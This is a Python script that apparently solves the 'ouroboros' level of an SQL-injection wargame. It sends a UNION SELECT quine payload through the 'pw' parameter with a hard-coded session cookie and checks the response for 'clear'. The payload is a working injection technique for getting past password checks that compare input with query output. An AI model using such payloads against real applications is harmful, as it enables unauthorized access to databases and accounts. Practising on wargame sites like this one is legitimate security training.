import requests

url = 'https://los.rubiya.kr/chall/ouroboros_e3f483f087c922c84373b49950c212a9.php'

payload = """'UNION SELECT CONCAT(CHAR(39),REPLACE(REPLACE('UNION SELECT CONCAT(CHAR(39),REPLACE(REPLACE("$",CHAR(34),CHAR(39)),CHAR(36),"$")) AS Quine#',CHAR(34),CHAR(39)),CHAR(36),'UNION SELECT CONCAT(CHAR(39),REPLACE(REPLACE("$",CHAR(34),CHAR(39)),CHAR(36),"$")) AS Quine#')) AS Quine#"""

res = requests.get(url, params={
    'pw': payload
}, cookies={'PHPSESSID': 'hlg7hj4bu7glbgn5fqj4dtajfn'})

if "clear" in res.text.lower():
    print("> Success")